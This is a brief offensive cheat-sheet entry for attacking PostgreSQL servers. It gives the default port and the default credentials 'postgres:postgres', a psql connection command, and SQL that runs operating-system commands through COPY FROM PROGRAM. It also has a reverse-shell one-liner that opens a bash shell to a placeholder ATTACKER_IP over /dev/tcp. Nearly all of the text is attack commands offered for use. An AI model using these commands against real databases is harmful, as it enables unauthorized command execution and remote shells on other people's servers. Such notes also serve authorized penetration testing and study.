Usual port: 5432
Default Credentials: postgres:postgres

Common Actions:

-Using psql to connect with the server:

```
psql -h <serverip> -p <port> -U <username>
```

-Using psql to execute shell command (require `pg_execute_server_program`)

-Viewing its output:
```
CREATE TABLE cmd_output (line text);
COPY cmd_output FROM PROGRAM 'id';
SELECT * FROM cmd_output;
```

-Giving a revshell:
```
COPY (SELECT '') TO PROGRAM 'bash -c "bash -i >& /dev/tcp/ATTACKER_IP/ATTACKER_PORT 0>&1"';
```

